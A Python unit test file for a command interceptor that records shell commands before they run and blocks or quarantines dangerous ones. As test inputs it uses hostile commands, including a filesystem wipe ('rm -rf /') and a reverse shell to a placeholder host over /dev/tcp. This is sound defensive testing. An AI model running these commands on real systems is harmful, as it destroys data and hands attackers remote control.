"""Tests for interceptor.py — CommandInterceptor pre-execution hook."""

from __future__ import annotations

from pathlib import Path
from unittest.mock import MagicMock, patch

import unittest

from retrace.interceptor import (
    CommandInterceptor,
    InterceptResult,
    InterceptVerdict,
    quick_intercept,
)
from retrace.preventive import (
    DetectionEvent,
    PreventiveManager,
    PreventionResult,
    Severity,
    Verdict,
)


def _make_conn_mock():
    conn = MagicMock()
    conn.commit = MagicMock()
    conn.close = MagicMock()
    return conn


def _make_interceptor(manager=None, fail_open=True, db_path=None):
    return CommandInterceptor(
        db_path=db_path or Path(":memory:"),
        manager=manager,
        fail_open=fail_open,
    )


def _alert(severity="critical", rule="destructive-command", confidence=0.99):
    return {
        "rule": rule,
        "severity": severity,
        "confidence": confidence,
        "message": "test alert",
        "samples": [],
    }


class TestCommandInterceptorAllow(unittest.TestCase):
    def test_intercept_allow_no_detection(self):
        interceptor = _make_interceptor()
        mock_conn = _make_conn_mock()
        with patch("retrace.interceptor.connect", return_value=mock_conn), \
             patch("retrace.interceptor.insert_command", return_value="audit-123"), \
             patch("retrace.interceptor.detect", return_value=[]):
            result = interceptor.intercept("ls -la", pid=1, cwd="/tmp", user="elan")

        self.assertEqual(result.verdict, InterceptVerdict.ALLOW)
        self.assertEqual(result.command, "ls -la")
        self.assertEqual(result.audit_id, "audit-123")
        self.assertEqual(result.detail, "no detection fired")
        self.assertIsNone(result.rule_id)
        self.assertIsNone(result.severity)
        self.assertEqual(result.confidence, 0.0)
        self.assertEqual(result.preventions, [])
        mock_conn.commit.assert_called_once()
        mock_conn.close.assert_called_once()

    def test_intercept_always_records_before_detection(self):
        """Detective path is sacred: command recorded even when detection fires."""
        interceptor = _make_interceptor()
        mock_conn = _make_conn_mock()
        with patch("retrace.interceptor.connect", return_value=mock_conn), \
             patch("retrace.interceptor.insert_command", return_value="audit-999"), \
             patch("retrace.interceptor.detect", return_value=[_alert("critical", "destructive-command", 0.99)]), \
             patch("retrace.interceptor.PreventiveManager") as mock_pm_class:
            mock_manager = MagicMock()
            mock_manager.enforce.return_value = [
                PreventionResult(action="deny", success=True, detail="ok", backend="selinux"),
            ]
            mock_pm_class.return_value = mock_manager
            interceptor.manager = mock_manager
            result = interceptor.intercept("rm -rf /", pid=1, cwd="/", user="root")

        mock_conn.commit.assert_called_once()
        mock_manager.enforce.assert_called_once()
        self.assertEqual(result.verdict, InterceptVerdict.BLOCK)


class TestCommandInterceptorBlock(unittest.TestCase):
    def test_intercept_block_critical_successful_prevention(self):
        interceptor = _make_interceptor()
        mock_conn = _make_conn_mock()
        mock_manager = MagicMock(spec=PreventiveManager)
        mock_manager.enforce.return_value = [
            PreventionResult(action="kill_session", success=True, detail="killed", backend="selinux"),
            PreventionResult(action="block_egress", success=True, detail="egress blocked", backend="netfilter"),
            PreventionResult(action="deny", success=True, detail="labeled etc_t", backend="selinux"),
        ]
        interceptor.manager = mock_manager

        with patch("retrace.interceptor.connect", return_value=mock_conn), \
             patch("retrace.interceptor.insert_command", return_value="audit-456"), \
             patch("retrace.interceptor.detect", return_value=[_alert("critical", "destructive-command", 0.99)]):
            result = interceptor.intercept("rm -rf /", pid=1, cwd="/", user="root")

        self.assertEqual(result.verdict, InterceptVerdict.BLOCK)
        self.assertEqual(result.rule_id, "destructive-command")
        self.assertEqual(result.severity, "critical")
        self.assertEqual(result.confidence, 0.99)
        self.assertEqual(len(result.preventions), 3)
        self.assertTrue(all(p["success"] for p in result.preventions))
        self.assertEqual(result.detail, "blocked by preventive action")

    def test_intercept_quarantine_high_when_prevention_fails(self):
        interceptor = _make_interceptor()
        mock_conn = _make_conn_mock()
        mock_manager = MagicMock(spec=PreventiveManager)
        mock_manager.enforce.return_value = [
            PreventionResult(action="quarantine", success=False, detail="cgroup n/a", backend="cgroup"),
            PreventionResult(action="deny", success=False, detail="chcon failed", backend="selinux"),
        ]
        interceptor.manager = mock_manager

        with patch("retrace.interceptor.connect", return_value=mock_conn), \
             patch("retrace.interceptor.insert_command", return_value="audit-789"), \
             patch("retrace.interceptor.detect", return_value=[_alert("high", "reverse-shell", 0.85)]):
            result = interceptor.intercept("bash -i >& /dev/tcp/evil.com/4444 0>&1", pid=2, cwd="/home/elan", user="elan")

        self.assertEqual(result.verdict, InterceptVerdict.QUARANTINE)
        self.assertEqual(result.severity, "high")
        self.assertEqual(result.detail, "quarantined — high severity, no successful prevention")
        self.assertTrue(all(p["success"] is False for p in result.preventions))


class TestCommandInterceptorBelowThreshold(unittest.TestCase):
    def test_intercept_allow_medium_prevention_fails(self):
        interceptor = _make_interceptor()
        mock_conn = _make_conn_mock()
        mock_manager = MagicMock(spec=PreventiveManager)
        mock_manager.enforce.return_value = [
            PreventionResult(action="deny", success=False, detail="selinux unavailable", backend="selinux"),
        ]
        interceptor.manager = mock_manager

        with patch("retrace.interceptor.connect", return_value=mock_conn), \
             patch("retrace.interceptor.insert_command", return_value="audit-101"), \
             patch("retrace.interceptor.detect", return_value=[_alert("medium", "suspicious-flag", 0.4)]):
            result = interceptor.intercept("chmod 777 /tmp/file", pid=3, cwd="/tmp", user="elan")

        self.assertEqual(result.verdict, InterceptVerdict.ALLOW)
        self.assertEqual(result.severity, "medium")
        self.assertEqual(result.detail, "detected (suspicious-flag) but below prevention threshold")


class TestCommandInterceptorNoManager(unittest.TestCase):
    def test_intercept_fail_open_when_manager_none(self):
        """No manager -> fail-open, allow, but still logged."""
        interceptor = _make_interceptor(manager=None)
        mock_conn = _make_conn_mock()
        with patch("retrace.interceptor.connect", return_value=mock_conn), \
             patch("retrace.interceptor.insert_command", return_value="audit-303"), \
             patch("retrace.interceptor.detect", return_value=[_alert("critical", "destructive-command", 0.99)]):
            result = interceptor.intercept("rm -rf /", pid=1, cwd="/", user="root")

        self.assertEqual(result.verdict, InterceptVerdict.ALLOW)
        self.assertEqual(result.audit_id, "audit-303")
        self.assertEqual(result.preventions, [])
        self.assertEqual(result.detail, "no prevention manager configured")
        mock_conn.commit.assert_called_once()


class TestCommandInterceptorPreventionThrows(unittest.TestCase):
    def test_intercept_detective_path_sacred_when_prevention_throws(self):
        """Even if the preventive manager raises, the command is still recorded."""
        interceptor = _make_interceptor()
        mock_conn = _make_conn_mock()
        mock_manager = MagicMock(spec=PreventiveManager)
        mock_manager.enforce.side_effect = RuntimeError("manager exploded")
        interceptor.manager = mock_manager

        with patch("retrace.interceptor.connect", return_value=mock_conn), \
             patch("retrace.interceptor.insert_command", return_value="audit-202"), \
             patch("retrace.interceptor.detect", return_value=[_alert("critical", "destructive-command", 0.99)]):
            result = interceptor.intercept("rm -rf /", pid=1, cwd="/", user="root")

        # Detective path ran before prevention threw
        mock_conn.commit.assert_called_once()
        mock_conn.close.assert_called_once()
        # Prevention errored -> no successful preventions -> fall back by severity
        self.assertEqual(result.verdict, InterceptVerdict.QUARANTINE)
        self.assertEqual(result.preventions, [])


class TestQuickIntercept(unittest.TestCase):
    def test_quick_intercept_delegates_to_interceptor(self):
        mock_result = InterceptResult(verdict=InterceptVerdict.ALLOW, command="echo hi")
        with patch("retrace.interceptor.CommandInterceptor") as mock_ci_class:
            mock_instance = MagicMock()
            mock_instance.intercept.return_value = mock_result
            mock_ci_class.return_value = mock_instance

            result = quick_intercept("echo hi", pid=42, cwd="/home/elan", user="elan")

            self.assertIs(result, mock_result)
            mock_ci_class.assert_called_once()
            mock_instance.intercept.assert_called_once_with("echo hi", pid=42, cwd="/home/elan", user="elan")


if __name__ == "__main__":
    unittest.main()
